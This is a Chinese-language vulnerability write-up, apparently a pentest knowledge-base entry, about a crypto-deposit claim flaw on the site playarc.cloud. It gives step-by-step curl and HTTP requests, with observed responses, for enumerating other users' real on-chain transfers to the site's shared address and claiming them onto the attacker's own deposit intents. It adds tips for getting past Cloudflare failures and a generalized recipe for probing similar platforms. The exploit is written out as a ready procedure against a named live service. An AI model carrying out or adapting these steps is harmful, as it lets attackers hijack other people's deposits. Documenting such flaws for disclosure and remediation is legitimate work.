# playarc.cloud /api/crypto-deposit 充值 claim 抢注：他人真实链上入账可被任意账号抢占

## 一句话结论

`POST /api/crypto-deposit/intents/{id}/claim` 对链上交易的校验只有一条——**「这笔 tx 是不是打到全站共享收款地址的受支持代币转账」**。它不校验：

- **金额**：不校验实收是否等于 intent 的 `requestedUsd`，多收少收都按 intent 请求值记账；
- **付款人**：不校验 tx 的 from 是否属于当前账号；
- **时效**：不校验交易时间/确认数（31 万+ 确认的几个月前老交易照样收）；
- **归属**：intent 本身有属主校验（跨用户 403），但 tx 没有绑定人。

而去重是**全站先到先得**（仅以 tx 哈希为键）。后果：任何人仅凭公开链上数据，就能把别人已经完成的真实充值抢注到自己 1/5/100 USD 的入金单上，`usdCredited` 按自己的请求值入账；真正的付款人之后再去登记同一 tx，只会得到「该交易已为另一订单登记」。

## 前置条件

1. 任意已注册账号的主站会话：Cookie `ps5webkit_admin=<session>`，另带 `ps.country=<REGION>`。注册只需匿名邮箱 + 邮件验证（同站注册链），无需审核、充值、KYC。
2. 能从 `GET /api/crypto-deposit/assets` 拿到当轮共享收款地址（全站唯一；同站 `/fx/ledger/health` 也会泄露同一地址，见 kb#957）。
3. 有公网链上浏览器访问（Blockscout / Etherscan 类公开 API 即可），用于枚举该地址的历史 incoming 代币转账。
4. 传输：`curl -sk --noproxy '*'` 直连；本机代理会改写响应造成假阴性；Cloudflare 边缘对高频请求会直接断 TLS（HTTP 000），请求间隔 ≥1s。
5. 需要一个自己的第二身份做去重对照（可选但强烈建议）。

## 侦察：确认「共享地址 + 可枚举的他人入账」

```bash
T=https://playarc.cloud
C='Cookie: ps5webkit_admin=<SID>; ps.country=<REGION>'

curl -sS -k --noproxy '*' "$T/api/crypto-deposit/assets" -H "$C"
```

判据：200，返回 `receiveAddress`（形如 `0x8f49dcEb791d2f9982094b1aa9a82c8383f54703`）、`preferStablecoins=true`、`chains` 含 ethereum(1)/bsc(56)/polygon(137)/arbitrum(42161) 及各链 USDT/USDC/DAI 合约地址。

```bash
curl -sS "https://eth.blockscout.com/api?module=account&action=tokentx&address=<receiveAddress>&page=1&offset=100&sort=desc"
```

判据：返回该地址的历史代币转账列表；筛选 `to=<receiveAddress>` 的 incoming USDT，记录 `hash`、`value`（代币精度按合约 decimals）、`blockNumber`。实测该地址当时有 4 笔真实入账：125.00 / 217.50 / 172.41 / 20.00 USDT。

> 这一步是整条链的关键素材来源：**不需要任何权限，也不需要自己出钱**。

## 复现链（四步 + 两组对照）

### ① 建一个小额 intent，拿 intentId 与应付金额

```http
POST /api/crypto-deposit/intents
Content-Type: application/json
Cookie: ps5webkit_admin=<SID>; ps.country=<REGION>

{"usd":5,"chain":"ethereum","asset":"USDT"}
```

判据：200，`{"id":"<uuid>","status":"Pending","requestedUsd":"5","amountBaseUnits":"5000001","receiveAddress":"<共享地址>","requiredConfirmations":12}`。记下 `id`。

### ② 用他人真实入账 tx 去 claim（金额故意不匹配）

```http
POST /api/crypto-deposit/intents/<intentId>/claim
Content-Type: application/json
Cookie: ps5webkit_admin=<SID>; ps.country=<REGION>

{"tx":"0x<上一步枚举到的他人真实 tx 哈希>"}
```

判据（实测）：`200 {"status":"Paid","usdCredited":"5","txHash":"0x...","confirmations":312656,"requiredConfirmations":12}`。

两个同时成立的反常点：
- tx 实际入账 125 USDT，intent 只请求 5 USD → 按 5 记账；
- `confirmations` 31 万（数月前的老交易）→ 仍在 `requiredConfirmations=12` 的规则下被接受。

### ③ 反向金额不匹配（实收 < 请求）也照样通过

```http
POST /api/crypto-deposit/intents        {"usd":100,"chain":"ethereum","asset":"USDT"}
POST /api/crypto-deposit/intents/<id2>/claim   {"tx":"0x<另一笔 172.41 USDT 的真实 tx>"}
```

判据：intent 200；claim `200 {"status":"Paid","usdCredited":"100","confirmations":335100}`；随后 `GET /api/crypto-deposit/intents/<id2>` 复核 `status=Paid`、`usdCredited=100`、`txHash` 一致。

→ 说明校验不是「金额相等」，也不是「至少收够」，而是完全不看金额。

### ④ 极端超额也通过（217 倍）

```http
POST /api/crypto-deposit/intents        {"usd":1,"chain":"ethereum","asset":"USDT"}
POST /api/crypto-deposit/intents/<id3>/claim   {"tx":"0x<217.50 USDT 的真实 tx>"}
```

判据：claim 先回 `200 {"status":"Confirming","confirmations":0,"requiredConfirmations":12}`；轮询 `GET /api/crypto-deposit/intents/<id3>` 后变 `{"status":"Paid","usdCredited":"1.000001","confirmations":335100}`。

→ 状态机自动推进，无需人工审核。

### ⑤ 去重是「全局先到先得」（核心机理，必须做）

用第二身份 B（另一个自建账号）建自己的 intent，把**同一个 tx** 再投一次：

```http
POST /api/crypto-deposit/intents/<B的intentId>/claim
Cookie: ps5webkit_admin=<B_SID>; ps.country=<REGION>

{"tx":"0x<c9ed3f75... 同一笔 217.50 USDT>"}
```

判据：`400|87 {"error":"این تراکنش قبلاً برای سفارش دیگری ثبت شده"}`（该交易已为另一订单登记）。

→ 去重键只有 tx 哈希、不含付款人/归属信息。**先 claim 的人赢，正主永久失去登记权**。这是本条从「记账口径缺陷」升级为「跨用户资金归属劫持」的关键。

### ⑥ 排除误报为 IDOR（对象级鉴权对照）

```http
GET  /api/crypto-deposit/intents/<A的id>   Cookie: B 会话   → 403
GET  /api/crypto-deposit/intents/<A的id>   匿名           → 401
POST /api/crypto-deposit/intents/<A的id>/claim  Cookie: B → 403
```

→ intent 对象本身有属主校验；缺口只存在于 claim 的**内容校验**（金额/付款人/时效），不要写成 IDOR。

## 判据汇总（可直接对照）

| 观察点 | 期望（若校验健全） | 实测 |
|---|---|---|
| $5 intent 收 125 USDT | 400 金额不符 | 200 Paid, usdCredited=5, confirmations=312656 |
| $100 intent 收 172.41 USDT | 400 实收不足 | 200 Paid, usdCredited=100 |
| $1 intent 收 217.5 USDT | 400 超额 | 200 → Paid, usdCredited=1.000001 |
| 同一 tx 第二个账号再 claim | 若无全局去重应可登记 | 400「该交易已为另一订单登记」 |
| 跨账号读/写他人 intent | 403 | 403（成立，故非 IDOR） |
| 匿名读 intent | 401 | 401 |

## 边界（不要夸大）

- 4 笔 claim 全部到 Paid 后，`GET /api/wallet/me` 与 `GET /api/ledger/me` 的 `balance` 仍为 38.32 GENY、`updatedAt` 早于全部 claim、`recent` 无充值类流水。前端在 `status=paid` 时会提示「充值已确认」，说明设计上应转 GENY，但实测未同步。
- 因此本条只宣称「**入金单被他人真实 tx 置为 Paid、按自己请求值记账、并剥夺正主登记权**」的资金归属劫持，不宣称「已实际铸出可用余额」。余额未入账的可能原因：异步结算、需 auth 域会话、或仅入金单记账——复用时先查 `GET /api/money/topups/mine`（实测无 auth 域会话回 401 `LOGIN_REQUIRED`）。
- 未做任何真实链上转账；全部 claim 使用的都是他人已发生的真实入账 tx。

## 失败时的常见原因

1. **走本机代理** → Cloudflare 返回 403/改写页/HTTP 000；必须 `--noproxy '*'`，并先做一次 `GET /api/admin/me` 确认会话有效（期望 200 且 role=User）。
2. **拿别人的 intent 去 claim** → 403；必须先在**自己账号**下建 intent。
3. **tx 不在共享地址的受支持链/代币白名单内** → 被拒；先按 `/api/crypto-deposit/assets` 的 chains/assets 对齐（地址、链、代币三者必须完全匹配）。
4. **tx 已被别人登记** → 400「该交易已为另一订单登记」；换一笔尚未被认领的 inbound tx（链上公开可查，通常持续有新入账）。
5. **只看到 Confirming 就判失败** → 该状态会轮询推进到 Paid，`GET /api/crypto-deposit/intents/{id}` 复核即可。
6. **波斯语错误文案当成系统异常** → 该站错误消息为波斯语，`400|87` 的「این تراکنش قبلاً برای سفارش دیگری ثبت شده」是业务去重提示，不是崩溃。
7. **请求过密** → TLS 直断；间隔 ≥1s，串行执行。

## 证伪条件（出现任一即本条不成立）

1. `usd=5` 的 intent claim 125 USDT 的 tx 返回 400（金额不符被拒）；
2. `usd=100` 的 intent claim 172.41 USDT 的 tx 返回 400（实收不足被拒）；
3. confirmations 数十万的旧交易被拒（存在时效校验）；
4. 同一 tx 在第二个账号的 intent 上返回 200（不存在全局去重，机理判断错误）；
5. 该地址不是 `/api/crypto-deposit/assets` 返回的官方 `receiveAddress`。

实测 ①~⑤ 均未出现。

## 定级依据（high）

- **不是 medium**：这是跨用户的资金归属劫持——攻击者无需任何链上资产，仅凭公开链上数据即可把他人已完成的真实充值抢注到自己名下（1 USD intent 吸收 217.5 USDT），且全局去重使正主永久失去该笔充值的登记权，属实质资产损害，不是展示问题。
- **不是 critical**：受限于未观测到 GENY 实际入账（见「边界」），且需要受害者先发生链上充值，验证窗口依赖公开可查的链上交易。
- 影响面：任意已注册账号（匿名邮箱 + 邮件验证即可）都能复现；共享地址全站唯一，因此**所有用户的充值互相可抢**。

## 复用价值

这是「共享收款地址 + 用户自建入金单 + 手动/半自动 claim」这类加密充值模型的通用探针：

1. 先看 `assets` 是否全站一个地址（是则所有用户互为潜在受害者）；
2. 拉该地址公开链上历史 inbound tx 作为零成本素材；
3. 建**金额故意不匹配**（大额 tx 配 1 USD intent、小额 tx 配大额 intent）的 intent 各 claim 一次，看是否按请求值记账；
4. 换第二个账号对同一 tx 再 claim，判断去重键是否含付款人；
5. 最后读钱包/账本确认「入金单状态」与「实际余额」是否一致，避免把「记账」误报成「到账」。